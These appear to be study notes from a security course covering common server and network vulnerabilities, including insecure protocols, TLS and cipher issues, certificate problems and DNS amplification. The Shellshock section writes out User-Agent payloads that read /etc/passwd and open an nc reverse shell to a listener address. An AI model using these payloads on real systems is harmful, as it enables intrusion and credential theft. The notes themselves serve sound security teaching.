Common Vulnerabilities Pt.1
---------------------------

- Servers/Endpoints

-   Missing Patches
-   Unsupported OS and/or Apps
-   Buffer Overflows
-   Priv Esc
-   Arbitrary Code Execution
    -   Remote Code Execution
        -   Shellshock Demo
            -   In "User Agent" field
            -   Test for Shellshock
                -   `() { :;}; echo $(</etc/passwd)`
            -   Start listener
            -   `() { :;}; /usr/bin/nc -nv 192.168.55.196 9999 -e /bin/bash`

Common Vulnerabilities Pt.2
---------------------------

-   Insecure Protocol use
    -   FTP
    -   Telnet
-   Debugging Modes
    -   Used to help dev troubleshoot issues
    -   May leak critical info
        -   Database info
        -   Authentication mechanisms

- Network infrastructure

-   SSL/TLS issues
    -   They are not the same
        -   SSL is compromised and insecure
        -   TLS replacement for SSL
    -   The latest version should be used
        -   Sometimes older versions are used for backward compatibility
-   Insecure ciphers
    -   Not all cipher suites are made equally
    -   Cipher negotiation
        -   Client contacts server and requests secure connection
            -   ClientHello message
            -   List of supported ciphers sent to server
        -   Server responds with ServerHello message
            -   Defines the cipher that will be used for the conversation
            -   Typically uses the most secure cipher that both client and server support
    -   `nmap --script ssl-cert,ssl-enum-ciphers -n -p 443 itpro.tv`
-   Certificate issues
    -   Cert name and Server Name mismatch
        -   Could be a fake cert taken from a legit site
    -   Cert expiration
        -   Probably just forgot to renew
    -   Unknown CA
        -   Can you trust certs from a CA that isn't known?
            -   If they're yours. YES
-   DNS
    -   All the oldies but goldies
        -   patches, buffer overflows, code exec, etc.
    -   Amplification attacks
        -   Attacker sends DNS requests using IP of target/victim
        -   Requests are small, but replies are much bigger
        -   Replies are sent to victim
            -   Isn't DoS fun
-   Internal IP Disclosure
    -   Helps attackers map internal systems behind firewall
    -   Can see these show up in HTTP headers